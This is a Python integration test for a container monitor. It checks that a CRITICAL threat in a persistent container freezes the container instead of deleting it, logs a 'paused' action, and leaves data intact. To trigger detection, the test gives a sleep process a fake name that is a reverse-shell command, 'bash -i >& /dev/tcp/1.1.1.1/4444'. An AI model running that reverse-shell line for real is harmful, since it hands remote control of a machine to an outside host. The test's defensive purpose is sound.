"""Test that a CRITICAL threat pauses a persistent container instead of
deleting it.

Tests that:
1. With auto_kill_on_critical=true and [container] persistent = true, a
   CRITICAL threat freezes the container and keeps it. auto_pause_on_high is
   off, so the HIGH exec event of the same process cannot freeze it first.
2. The audit log records action="paused" for the CRITICAL threat, and no kill.
3. After `coi unfreeze`, a file written before the threat is still there.
"""

import subprocess
import time

from support.monitoring import (
    get_container_state,
    get_threat_events,
    monitored_shell,
)

SLOT = 3
MARKER = "/var/tmp/coi-persistent-marker"

CONFIG = """
[container]
persistent = true

[network]
mode = "open"

[monitoring]
enabled = true
auto_pause_on_high = false
auto_kill_on_critical = true
poll_interval_sec = 1
file_read_threshold_mb = 500
file_read_rate_mb_per_sec = 1000
"""


def test_critical_threat_pauses_persistent_container(test_workspace, coi_binary):
    with monitored_shell(test_workspace, coi_binary, SLOT, CONFIG) as (container_name, holders):
        subprocess.run(
            ["incus", "exec", container_name, "--", "sh", "-c", f"echo kept > {MARKER}"],
            timeout=30,
            check=True,
        )

        holders.append(
            subprocess.Popen(
                [
                    "incus",
                    "exec",
                    container_name,
                    "--",
                    "bash",
                    "-c",
                    "exec -a 'bash -i >& /dev/tcp/1.1.1.1/4444' sleep 120",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        )

        state = get_container_state(container_name)
        events = get_threat_events(container_name)
        paused = []
        deadline = time.monotonic() + 60
        while time.monotonic() < deadline and not (state == "Frozen" and paused):
            time.sleep(1)
            state = get_container_state(container_name)
            events = get_threat_events(container_name)
            paused = [
                e for e in events if e.get("level") == "critical" and e.get("action") == "paused"
            ]

        assert state == "Frozen", f"Expected Frozen, got {state!r}. Events: {events}"
        assert paused, f"Expected a critical action='paused' event. Events: {events}"
        assert not [e for e in events if e.get("action") == "killed"], events

        result = subprocess.run(
            [coi_binary, "unfreeze", container_name],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        assert result.returncode == 0, result.stderr
        marker = subprocess.run(
            ["incus", "exec", container_name, "--", "cat", MARKER],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        assert marker.stdout.strip() == "kept", marker
